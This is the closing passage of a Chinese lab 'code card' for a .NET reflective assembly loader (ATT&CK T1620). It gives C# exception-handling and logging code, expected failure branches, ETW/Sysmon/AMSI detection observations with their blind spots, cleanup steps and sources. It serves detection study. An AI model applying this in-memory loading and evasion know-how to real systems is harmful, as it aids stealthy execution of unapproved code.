            // 无参入口固定返回空 object[]；调用方提供了 entryArgs 时只记 WARN 提示忽略，不改变调用行为。
            if (ps.Length == 0)
            { if (entryArgs.Length > 0) Log("WARN", "entry.args_ignored", 0,
                "entry takes no parameters", null, null, null, null);
              // 显式空数组，比给 Invoke 传 null 更易判读。
              return new object[0]; }   // 显式空数组，比传 null 更易判读
            // 单 string[] 形参按分号拆分 <ENTRY_ARGS>。
            if (ps.Length == 1 && ps[0].ParameterType == typeof(string[]))
                // 空串转空 string[]，避免把空串当成一个有效参数。
                return new object[] { entryArgs.Length == 0 ? new string[0] :
                    // 以 ; 为分隔符且不移除空项，保持参数顺序与位置对应。
                    entryArgs.Split(new char[] { ';' }, StringSplitOptions.None) };
            // 单 string 形参直接把 <ENTRY_ARGS> 原文作为一个参数传入。
            if (ps.Length == 1 && ps[0].ParameterType == typeof(string)) return new object[] { entryArgs };
            // 其他签名一律拒绝，不做隐式类型转换以免掩盖配置错误。
            throw new ArgumentException("E_VERIFY: unsupported entry signature; expected (), (string) or (string[])");
        }
```
条件：见卡头前提；仅支持 `()`、`(string)`、`(string[])` 三种入口形参签名；`--mode instance` 要求公共无参构造，`<ENTRY_TYPE>`/`<ENTRY_METHOD>` 已由配置校验为非空。
检测/噪声：入口方法首次执行产生 `MethodJittingStarted` 等 JIT 事件，被调方法内的文件/网络/日志行为由自备无害程序集决定；入口异常经 `TargetInvocationException` 解包后记 `entry.failed`，实例 `Dispose` 失败只记 WARN。

### 14. 异常解包、退出码映射与失败日志

本段把 `TargetInvocationException` 解包为真实异常，按异常类型映射到 D02 退出码 0–4，生成去除换行并截断的 `短码: 异常类型: 原因` 文本，并由 `LogAndExit` 统一写 ERROR 日志后返回退出码。输入为捕获的异常与事件上下文，输出为退出码；`UnauthorizedAccessException` 归 4，文件/类型/方法缺失归 1，格式/校验失败归 3，网络/IO/超时及未分类异常归 2。

```csharp
// DotNet反射加载器.cs 第 14/15 段：异常解包、退出码映射与失败日志
        // .NET Framework 4.8 无 BindingFlags.DoNotWrapExceptions，两套运行时均手工解包。
        // Unwrap：解包反射调用的 TargetInvocationException 包装。
        // 输入捕获的 Exception，返回 InnerException（若存在）或原异常；用于避免只看外层异常类型而误判退出码。
        private static Exception Unwrap(Exception ex)
        // 尝试将异常转为 TargetInvocationException。
        { TargetInvocationException tie = ex as TargetInvocationException;
          // 仅当包装存在且 InnerException 非空时返回内层真实异常。
          return tie != null && tie.InnerException != null ? tie.InnerException : ex; }

        // ExitCodeFor：按异常类型映射 D02 退出码 0-4。
        // 输入已解包的 Exception，返回 4（权限）、1（参数/资源/入口缺失）、3（格式/校验失败）或 2（网络/超时/IO/未分类）。
        // 无抛异常分支；HttpRequestException 用全名字符串比较以兼容 .NET Framework 4.8 编译。
        private static int ExitCodeFor(Exception ex)
        {
            // 访问被拒归 E_PERM(4)。
            if (ex is UnauthorizedAccessException) return 4;                                  // E_PERM
            // 文件/目录/类型/方法/成员缺失归退出码 1。
            if (ex is FileNotFoundException || ex is DirectoryNotFoundException ||
                ex is TypeLoadException || ex is MissingMethodException || ex is MissingMemberException) return 1;
            // 映像格式、程序集加载、参数或数据校验失败归 E_VERIFY(3)。
            if (ex is BadImageFormatException || ex is FileLoadException ||
                ex is ArgumentException || ex is FormatException || ex is InvalidDataException ||
                ex is NotSupportedException) return 3;                                        // E_VERIFY
            // 网络、超时与 IO 异常归退出码 2；字符串全名匹配避免在旧框架强引用新类型。
            if (ex is WebException || ex is TimeoutException || ex is IOException ||
                ex.GetType().FullName == "System.Net.Http.HttpRequestException") return 2;    // E_NET/E_TIMEOUT
            // 其余未分类异常统一归 E_INTERNAL(2)。
            return 2;                                                                        // E_INTERNAL
        }

        // ShortError：生成日志 err 字段的「短码: 异常类型: 截断原因」文本。
        // 输入退出码 rc 与已解包异常，返回单句短文本；异常消息经 TrimForLog 截断到 180 字符并去除换行，防止日志注入。
        private static string ShortError(int rc, Exception ex)
        {
            // 按 D02 结果码表选择短码；rc=2 统一用 E_INTERNAL（网络短码已在专门事件给出）。
            string code = rc == 0 ? "E_OK" : rc == 1 ? "E_ARG" : rc == 3 ? "E_VERIFY" : rc == 4 ? "E_PERM" : "E_INTERNAL";
            // 拼接短码、异常类型名与脱敏后的消息。
            return code + ": " + ex.GetType().Name + ": " + TrimForLog(ex.Message, 180);
        }

        // 统一解包并记录失败，返回 D02 退出码，避免在每条调用链重复 catch 样板。
        // LogAndExit：解包异常、映射退出码并写一条 ERROR 日志后返回该退出码。
        // 输入事件名 ev、消息 msg、原始异常 ex 及可选 remoteAddr/bytes/durationMs，输出 0-4 退出码供调用方直接 return。
        // 不重新抛出异常，也不改变日志阈值；错误文本由 ShortError 单行化与截断。
        private static int LogAndExit(string ev, string msg, Exception ex,
            string remoteAddr, long? bytes, long? durationMs)
        {
            // 先解包 TargetInvocationException 取得真实异常。
            Exception real = Unwrap(ex);
            // 按真实异常类型确定 D02 退出码。
            int rc = ExitCodeFor(real);
            // 记录 ERROR 事件，附带短码、脱敏地址、字节数与耗时。
            Log("ERROR", ev, rc, msg, ShortError(rc, real), remoteAddr, bytes, durationMs);
            // 把映射后的退出码交回调用链。
            return rc;
        }
```
条件：见卡头前提；本段为纯内存异常归一，不改变异常本身或进程状态，调用方须传入已确定的事件名与消息。
检测/噪声：无独立行为，随主流程（Main 入口与主流程编排、InvokeEntry 与 BuildInvokeArgs 入口调用）触发；只影响自产 ERROR 日志内容，异常消息截断到 180 字符且不含换行。

### 15. JSON Lines 日志、脱敏工具与帮助文本

本段实现 D02 第 4 节 JSON Lines 日志：按 `<LOG_LEVEL>` 过滤，向 `stderr` 输出固定字段与可选字段，非空 `<LOG_FILE>` 时以 UTF-8 无 BOM 追加写文件；另提供 JSON 转义、日志单行截断、程序集简单名与 SHA-256 前缀、UTC 计时及 `PrintHelp`。输入为事件参数与可选文件路径，无返回值；写日志文件失败仅补一条 WARN，不覆盖主流程退出码。

```csharp
// DotNet反射加载器.cs 第 15/15 段：JSON Lines 日志、脱敏工具与帮助文本
        // ---------------------- 日志：D02 第 4 节 JSON Lines ----------------------
        // LevelToThreshold：把级别名映射为 0..3 比较阈值。
        // 输入 DEBUG/INFO/WARN/ERROR 级别字符串，返回对应整数；未知值按 ERROR(3) 处理，配置阶段已校验枚举。
        private static int LevelToThreshold(string l)
        // 按级别严格程度递增编号，供 Log 与 _logThreshold 比较。
        { return l == "DEBUG" ? 0 : l == "INFO" ? 1 : l == "WARN" ? 2 : 3; }

        // Log：按 D02 第 4 节输出单行 JSON Lines 到 stderr，可选同步追加 <LOG_FILE>。
        // 输入 level/eventName/rc/msg 及可选 err/remoteAddr/bytes/durationMs，无返回值；所有文本字段经截断与 JSON 转义，可选字段为空时不输出。
        // 失败分支：级别低于 _logThreshold 时直接返回；写 <LOG_FILE> 失败只补一条简化 WARN JSON 到 stderr，不改变主流程退出码。
        private static void Log(string level, string eventName, int rc, string msg,
            string err, string remoteAddr, long? bytes, long? durationMs)
        {
            // 低于全局阈值的日志直接丢弃，减少常规运行噪声。
            if (LevelToThreshold(level) < _logThreshold) return;
            // 预分配 512 字符缓冲，按固定字段顺序拼接单行 JSON。
            StringBuilder sb = new StringBuilder(512);
            // ts 为 RFC 3339 UTC 毫秒时间戳（带 Z）；随后输出 level、component 与 event 三个固定字段。
            sb.Append("{\"ts\":\"").Append(DateTime.UtcNow.ToString("yyyy-MM-ddTHH:mm:ss.fff'Z'", CultureInfo.InvariantCulture))
              // component 固定 dotnet-loader，与卡头及检测映射一致。
              .Append("\",\"level\":\"").Append(level).Append("\",\"component\":\"").Append(ComponentName)
              // session_id/task_id 固定空串，rc 取 0-4。
              .Append("\",\"event\":\"").Append(eventName).Append("\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":")
              // rc 用不变量文化格式输出整数，避免区域千分位影响 JSON 语法。
              .Append(rc.ToString(CultureInfo.InvariantCulture))
              // msg 截断到 256 字符并转义后收尾。
              .Append(",\"msg\":\"").Append(JsonEscape(TrimForLog(msg, 256))).Append('"');
            // 可选 err：非空才追加，并同样截断与转义。
            if (!string.IsNullOrEmpty(err)) sb.Append(",\"err\":\"").Append(JsonEscape(TrimForLog(err, 256))).Append('"');
            // 可选 remote_addr：只含 IP:端口，截断到 128 字符。
            if (!string.IsNullOrEmpty(remoteAddr)) sb.Append(",\"remote_addr\":\"")
                .Append(JsonEscape(TrimForLog(remoteAddr, 128))).Append('"');
            // 可选 bytes：本次读取的实际字节数。
            if (bytes.HasValue) sb.Append(",\"bytes\":").Append(bytes.Value.ToString(CultureInfo.InvariantCulture));
            // 可选 duration_ms：非负整数耗时。
            if (durationMs.HasValue) sb.Append(",\"duration_ms\":").Append(durationMs.Value.ToString(CultureInfo.InvariantCulture));
            // 闭合 JSON 对象，不输出任何 null 字段。
            sb.Append('}');
            // line 为最终单行 JSON 文本。
            string line = sb.ToString();
            // 输出到 stderr；写失败不影响进程退出码。
            Console.Error.WriteLine(line);
            // 可选 <LOG_FILE>：UTF-8 无 BOM 追加；写失败只记 WARN，不掩盖主流程错误码。
            // 仅当 <LOG_FILE> 非空时执行文件追加。
            if (_logFilePath.Length > 0)
            {
                // 把文件写入包在 try/catch 中，隔离文件系统故障。
                try
                // append=true 且 UTF8Encoding(false) 保证无 BOM、不覆盖既有日志。
                { using (StreamWriter sw = new StreamWriter(_logFilePath, true, new UTF8Encoding(false))) sw.WriteLine(line); }
                // 文件写入异常只生成一条简化 WARN JSON，不改变主流程错误码。
                catch (Exception ex)
                // WARN 事件仅含组件名与异常类型，不泄露异常消息或路径。
                { Console.Error.WriteLine("{\"level\":\"WARN\",\"component\":\"" + ComponentName +
                    "\",\"event\":\"log.write_failed\",\"rc\":0,\"msg\":\"" + JsonEscape(ex.GetType().Name) + "\"}"); }
            }
        }

        // JsonEscape：把文本转义为 JSON 字符串内容（不含外层引号）。
        // 输入可能为 null，返回转义后的字符串；按 RFC 8259 处理引号、反斜杠与 C0 控制字符，其余字符原样保留。
        private static string JsonEscape(string s)
        {
            // null 视为空串，保证日志拼接不会抛出空引用异常。
            if (s == null) return "";
            // 预留少量额外容量，减少逐字符追加时的重分配。
            StringBuilder sb = new StringBuilder(s.Length + 8);
            // 逐 char 扫描文本。
            for (int i = 0; i < s.Length; i++)
            // c 为当前待转义字符。
            { char c = s[i];
              // 反斜杠与双引号前置反斜杠转义。
              if (c == '\\') sb.Append("\\\\"); else if (c == '"') sb.Append("\\\"");
              // 回车与换行转义为 \r/\n，保证每行 JSON 单行。
              else if (c == '\r') sb.Append("\\r"); else if (c == '\n') sb.Append("\\n");
              // 制表符转义为 \t。
              else if (c == '\t') sb.Append("\\t");
              // 其余 C0 控制字符转成 \u00xx 形式。
              else if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4", CultureInfo.InvariantCulture));
              // 可打印字符与 UTF-8 文本原样保留。
              else sb.Append(c); }
            // 返回转义结果。
            return sb.ToString();
        }
        // TrimForLog：将日志文本单行化并截断到 max 字符。
        // 输入 s 与上限 max，返回无 CR/LF 且长度 ≤max 的字符串；null/空串返回空串。
        // 无失败分支；用于 msg、err、remote_addr 与异常消息的脱敏截断。
        private static string TrimForLog(string s, int max)
        // 先把回车与换行替换为空格，再按上限截断，避免破坏 JSON Lines 单行结构。
        { if (string.IsNullOrEmpty(s)) return ""; s = s.Replace('\r', ' ').Replace('\n', ' ');
          return s.Length <= max ? s : s.Substring(0, max); }
        // SafeAssemblyName：安全读取程序集简单名并截断到 120 字符。
        // 输入 Assembly，返回简单名字符串或 (unnamed)；元数据读取抛异常时返回占位名，避免日志因元数据异常失败。
        private static string SafeAssemblyName(Assembly asm)
        // 读取 AssemblyName 并做空值检查。
        { try { AssemblyName an = asm.GetName();
                // 简单名为空时返回 (unnamed)，并做长度截断。
                return TrimForLog(an != null && an.Name != null ? an.Name : "(unnamed)", 120); }
          // 异常兜底返回占位名，不向外传播。
          catch (Exception) { return "(unnamed)"; } }
        // Sha256Prefix：计算字节数组的 SHA-256 前 4 字节十六进制摘要。
        // 输入 data，返回 8 位小写十六进制前缀；异常时返回 00000000。
        // 只用于 D02 脱敏摘要，不输出完整哈希或程序集内容。
        private static string Sha256Prefix(byte[] data)
        // 创建 SHA256 实例并保证释放。
        { try { using (SHA256 sha = SHA256.Create())
                   // 取哈希前 4 字节转十六进制、去连字符并转小写。
                   return BitConverter.ToString(sha.ComputeHash(data), 0, 4).Replace("-", "").ToLowerInvariant(); }
          // 哈希算法不可用时返回固定占位前缀。
          catch (Exception) { return "00000000"; } }
        // NowTicks：返回 UTC 当前滴答数，作为耗时计算起点。
        private static long NowTicks() { return DateTime.UtcNow.Ticks; }
        // ElapsedMs：把时间差换算为非负毫秒，供日志 duration_ms 使用；时钟回拨时归 0。
        private static long ElapsedMs(long t0) { long ms = (DateTime.UtcNow.Ticks - t0) / 10000L; return ms >= 0 ? ms : 0; }

        // PrintHelp：向 stderr 打印全部选项与靶场限定用法。
        // 无入参、无返回值；由 Main 在 --help 分支调用后退出 0，不改变配置或进程状态。
        private static void PrintHelp()
        {
            // 用法文本列出四层配置相关选项、三种来源、入口选项与 --selftest/--help 开关。
            Console.Error.WriteLine("R-C2X-40 .NET reflection loader (lab only)\n" +
                "  --config <path> --log-level <DEBUG|INFO|WARN|ERROR> --log-file <path>\n" +
                "  --source <resource|file|http> --resource-name <name> --payload-file <path>\n" +
                "  --assembly-url <loopback-url> --entry-type <name> --entry-method <name>\n" +
                "  --entry-args <text> --mode <entrypoint|instance> --selftest --help");
        }
    // Program 类结束：所有实现仅在当前进程内执行。
    }
// 命名空间结束。
}
```
条件：见卡头前提；`stderr` 须可写；启用 `<LOG_FILE>` 时目标路径须有追加写权限，且该路径已通过 260 字符与 `..` 穿越校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`stderr` 或 `<LOG_FILE>` 写入可被文件审计观测，内容只含路径、事件名、字节数、摘要前缀、耗时与截断错误，不写程序集内容或凭据。

## 预期行为与失败分支

- 正常模式（`--mode entrypoint`，`--source resource/file/http`）：四层合并成功 → 取到非空且 ≤64 MiB 的托管 PE 字节 → `Assembly.Load(byte[])` 返回 `Assembly` → 依赖解析回调已注册 → `Assembly.EntryPoint` 或指定方法经 `BuildInvokeArgs` 构造参数数组后 `Invoke`。入口 `void` 返回 `rc=0`；入口返回 `int` 时按 0–4 透传，越界归 2（`E_INTERNAL`）。日志依次出现 `config.merged`、`bytes.read`、`bytes.digest`、`resolve.registered`、`assembly.loaded`、`entry.invoke`、`entry.invoked`、`resolve.unregistered`。
- `--selftest`：依次记录 `config.merged`、`bytes.read`、`bytes.digest`、`resolve.registered`、`selftest.header`、`selftest.loaded`、`selftest.entry.metadata`、`resolve.unregistered`，不产生 `entry.invoke`；入口元数据检查通过则退出 0，类库无 `EntryPoint` 且未给 `<ENTRY_TYPE>` 时退出 1（`E_NOT_FOUND`）。
- 配置错误（未知参数、缺值、重复参数、枚举越界、`--source http` 缺 `<ASSEMBLY_URL>` 或 URL 非回环/私网、显式 `--config` 不存在）：退出 1（`E_ARG` / `E_NOT_FOUND`），不读取输入、不注册回调。
- JSON 错误（语法错误、UTF-8 BOM、非法 UTF-8、重复键、顶层非对象、嵌套字段、标量类型不符）：退出 3（`E_JSON` / `E_VERIFY`）。
- 输入错误（资源名不匹配、本地文件不存在、空字节、>64 MiB、非 `MZ`/`PE`/CLI 头、`BadImageFormatException`、`FileLoadException`）：退出 1（`E_NOT_FOUND`）或 3（`E_VERIFY`）；HTTP 连接失败/超时分别退出 2（`E_NET` / `E_TIMEOUT`）。
- 入口错误（类库无 `EntryPoint` 且未给 `<ENTRY_TYPE>`、类型/方法不存在、形参签名不是 `()`/`(string)`/`(string[])`）：退出 1（`E_NOT_FOUND`）或 3（`E_VERIFY`）；`Activator.CreateInstance` 无公共无参构造报 `MissingMethodException`，退出 1。
- 入口执行中抛异常：`TargetInvocationException` 解包后按真实异常映射，`UnauthorizedAccessException` 退出 4（`E_PERM`），`FileNotFoundException`/`TypeLoadException`/`MissingMethodException` 退出 1，其余退出 2（`E_INTERNAL`）。若使用 `--mode instance` 且实例实现 `IDisposable`，`finally` 仍尝试 `Dispose()`。
- 权限不足（读 `<CONFIG_FILE>`、写 `<LOG_FILE>`、读 `<PAYLOAD_PE>` 被拒）：退出 4（`E_PERM`）；写 `<LOG_FILE>` 失败只额外记一条 WARN 到 `stderr`，不覆盖原始错误码。
- 依赖解析回调内部异常或递归深度达 8：记录 `resolve.failed` / `resolve.depth_limit` 并返回 `null`，让 CLR 走默认绑定；最终缺失依赖仍由调用链上的 `FileNotFoundException`/`FileLoadException` 显现。

## 对应检测观测

观测分为四层，证据等级按库内约定标注：Sysmon 事件号与字段、PowerShell 4104 属 **[来源报告]**（见 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[无文件执行与脚本引擎：检测映射](../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)、[evtx-4104-script-block-logging](../../../../数字取证/Windows痕迹/Windows取证痕迹手册-Psmths/原文/execution/evtx-4104-script-block-logging.md)）；涉及 `Assembly.Load(byte[])` 的具体事件字段值为 **[预期推理]**，本卡与库内归档均未实机采集。

| 观测面 | 具体事件与字段 | 覆盖条件与盲区 |
| --- | --- | --- |
| ETW `Microsoft-Windows-DotNETRuntime`（GUID `E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4`） | Loader 关键字（常见清单 `0x4000`，**按目标版本清单核对，写卡时回填具体事件号**）下的程序集加载/模块加载事件，关注 `AssemblyName`、`AssemblyPath`（内存加载预期为空或不存在）、`ModuleILPath`、MVID；JIT 关键字的 `MethodJittingStarted` 含首次 JIT 的方法全名；Exception 关键字可见 `BadImageFormatException`、`FileNotFoundException`、`TargetInvocationException`；Rundown 补会话启动前已加载程序集 | 需订阅正确 provider 与关键字且缓冲充足；ETW 与 EventPipe 并行，只停 ETW 会话不等于运行时停发；关键词与事件号在 .NET Framework 4.8 与 .NET 6+ 清单间有差异，见 [托管代码执行：检测映射](../../../内存与执行环境/托管代码执行/检测映射.md) 2.1 节与 [05-dotnet-EventSource与运行时ETW发射](../../../终端检测机制深挖/ETW架构与绕过/拆解注释/05-dotnet-EventSource与运行时ETW发射.md) |
| 进程模块列表与 Sysmon | Sysmon 7（ImageLoad，`Image`/`LoadedImage` 路径）：预期**无指向内存程序集的落地 DLL 映像**，但可见 `clr.dll`/`coreclr.dll` 与 `mscoree.dll`（.NET Framework）；Sysmon 1（ProcessCreate，`CommandLine`/`ParentProcessGuid`）记录宿主启动参数；Sysmon 3（NetworkConnect，`DestinationIp`/`DestinationPort`）与 11（FileCreate）只在 HTTP/文件分支出现；Security 4688 需开启命令行审核 | 仅凭加载 `clr.dll`/`coreclr.dll` 不能断定执行了哪段托管代码；宿主已运行 CLR 时无新进程事件；Sysmon 对 `.NET LoadFrom` 是否记 7 需实测；本卡自身不产生落地 DLL，Sysmon 11 无对应程序集文件 |
| 脚本块日志与 AMSI | `Microsoft-Windows-PowerShell/Operational` 4104（ScriptBlock logging，`ScriptBlockText`）与 4103（Module logging）：仅当载荷或宿主经 PowerShell 提交脚本文本时覆盖；独立 C# 宿主直接调 `Assembly.Load(byte[])` **不产生 4104**；AMSI 扫描调用方提交内容，不扫描 CLR 内已加载的 IL，`Add-Type` 输入与字节数组是否提交 AMSI 在本库未核实 | ScriptBlock Logging 需事先启用；`-EncodedCommand` 在 4688 中为编码文本；「无 4104、无 AMSI 告警」不能作为无执行的结论，详见 [AMSI 架构与绕过：检测映射](../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md) 与 [ETW 架构与绕过：检测映射](../../../终端检测机制深挖/ETW架构与绕过/检测映射.md) |
| 网络与文件侧（对照） | HTTP 响应体以 `MZ` 开头、可选头含 CLR 数据目录、`Content-Type` 为 `application/octet-stream`/`application/x-msdownload`、URI 含 `.dll`/`.bin`；Sysmon 11 无本卡落盘 DLL；`<LOG_FILE>` 若启用会写出 JSON Lines | 仅 `--source http`/`file` 产生源头读取；HTTPS 下只有 SNI/连接元数据；分块或加密后无法把响应关联回 CLR 内程序集 |

ATT&CK 归类：`T1620` Reflective Code Loading（内存中加载并执行代码的主技术）、`T1055` Process Injection（相关技术族；本卡不跨进程注入，仅在需要描述同一反射加载家族时并列）、`T1027` Obfuscated Files or Information（加载器自身字符串/资源名混淆与编码字节的对照方向；本卡未实现混淆）。编号与名称仅用于检测映射，出处见文末；本卡专属检测规则映射条目**写卡时回填**，不编造已入库规则。库内相关材料：[T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)（含 `donut` CLR 注入与 `AssemblyPath` 为空的对照）、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)。

## 清理与回滚

- 进程内清理由源码 `finally` 完成：`AppDomain.CurrentDomain.AssemblyResolve -= _resolveHandler` 或 `AssemblyLoadContext.Default.Resolving -= _resolveHandler`，清空 `_resourceIndex`，各 `using` 释放资源流、`FileStream`、`WebClient`/`HttpClient`；依赖解析成功后的临时字节数组在 `Assembly.Load` 后 `Array.Clear`。
- 无法在进程内回滚的部分：`Assembly.Load(byte[])` 在 .NET Framework 中加载进当前 AppDomain、在 .NET 6+ 中创建不可收集的独立 ALC，均**不可卸载**。完整回滚方式是结束加载器进程、关闭对应 ETW 会话（若为本卡实验单独启动）、并恢复靶场虚拟机快照。
- 若启用 `<LOG_FILE>`，该文件由用户自建，清理时确认内容不含真实数据后删除并复验文件不存在；`<CONFIG_FILE>` 与自备无害程序集为实验输入，删除前先备份自有原件，不删库内材料。
- 若按构建行在仓库外生成了临时工程目录或 `.exe`，仅删除该次构建产物，不提交二进制；复验方法：目录内无 `.exe`/`.dll` 产物、进程列表中无加载器残留、ETW/Sysmon 采集会话已停止。本卡不创建注册表项、服务、计划任务或持久化文件，无需对应恢复命令。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖版本基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-40 清单行、认领状态与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`loader/` 用途与 R-C2X-40 行（本次按限制只写卡文件，未改 README 与交接表）。
- [托管代码执行：机制与源码拆解](../../../内存与执行环境/托管代码执行/机制与源码拆解.md)、[托管代码执行：检测映射](../../../内存与执行环境/托管代码执行/检测映射.md)：`Assembly.Load(byte[])` 的独立不可收集 ALC、依赖委托给 Default、AppDomain 与 ALC 差异、ETW/Sysmon/4104/AMSI 覆盖与盲区。
- [无文件执行与脚本引擎：检测映射](../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)：脚本块日志前提、AMSI 边界、`AssemblyPath` 为空的托管加载观测方向。
- [ETW 架构与绕过：检测映射](../../../终端检测机制深挖/ETW架构与绕过/检测映射.md)、[拆解注释 05：.NET EventSource 与运行时 ETW 发射](../../../终端检测机制深挖/ETW架构与绕过/拆解注释/05-dotnet-EventSource与运行时ETW发射.md)、[AMSI 架构与绕过：检测映射](../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)：provider GUID、ETW 与 EventPipe 并行关系、AMSI 覆盖边界。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[evtx-4104-script-block-logging](../../../../数字取证/Windows痕迹/Windows取证痕迹手册-Psmths/原文/execution/evtx-4104-script-block-logging.md)、[AMSI 反射降级](../规避/AMSI/AMSI反射降级.md)：事件字段与 .NET/PowerShell 相关约定（仅作参考，未复制其内容）。

### 出处明细

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| .NET 运行时源码（`Assembly.cs`、`AssemblyLoadContext.cs`、`AssemblyLoadContext.CoreCLR.cs`、`NativeRuntimeEventSource.cs`、`EventSource.cs`、`eventtrace.cpp`） | .NET 团队 / Microsoft | <https://github.com/dotnet/runtime> | 提交 `7cddb53fbc7fcc6c79a6b52c6b79566323ef1eee`（库内归档版本） | 2026-12-22 | MIT（见库内 [上游原文/README.md](../../../内存与执行环境/托管代码执行/上游原文/README.md) 与 [ETW 上游原文/README.md](../../../终端检测机制深挖/ETW架构与绕过/上游原文/README.md)） |
| .NET 文档：Assembly Loading Best Practices、Understanding AssemblyLoadContext、Hosting .NET | Microsoft | <https://learn.microsoft.com/en-us/dotnet/framework/deployment/best-practices-for-assembly-loading>、<https://learn.microsoft.com/en-us/dotnet/core/dependency-loading/understanding-assemblyloadcontext>、<https://learn.microsoft.com/en-us/dotnet/core/tutorials/netcore-hosting> | 库内归档版本（见 [机制与源码拆解](../../../内存与执行环境/托管代码执行/机制与源码拆解.md) 出处） | 2026-12-22 | 文档 CC BY 4.0、代码 MIT（以原站声明为准） |
| .NET Support Policy（构建工具链基线） | Microsoft | <https://dotnet.microsoft.com/en-us/platform/support/policy/dotnet-core> | 2026-12-22 核对：.NET 8 于 2026-11-10 结束支持；.NET 10 LTS 10.0.16 | 2026-12-22 | Microsoft 文档 CC BY 4.0（以原站声明为准） |
| MITRE ATT&CK：T1620 Reflective Code Loading、T1055 Process Injection、T1027 Obfuscated Files or Information | The MITRE Corporation | <https://attack.mitre.org/techniques/T1620/>、<https://attack.mitre.org/techniques/T1055/>、<https://attack.mitre.org/techniques/T1027/> | 在线文档，2026-12-22 取得 | 2026-12-22 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| .NET 反射加载器（本卡） | 本项目（WorkBuddy 补写） | 库内 `知识库/检测响应/免杀与终端规避/代码卡/loader/DotNet反射加载器.md` | R-C2X-D02 口径，卡内 C# 源码为原创 | 2026-12-22 | 项目补写，MIT |

未核实项：`Microsoft-Windows-DotNETRuntime` 在 .NET Framework 4.8 与 .NET 6+ 各清单中的 Loader 关键词与 AssemblyLoad/ModuleLoad 精确事件号及字段值（按目标版本核对，写卡时回填）；`Assembly.Load(byte[])` 在两种运行时下是否以及何时被 Sysmon 7 记录；`Add-Type` 源码与 `Assembly.Load(byte[])` 字节是否提交 AMSI 扫描；.NET 5+ 模块初始化器在 `--selftest` 中的实际触发条件；本卡源码未编译、未运行，证据状态为「文档核对」。
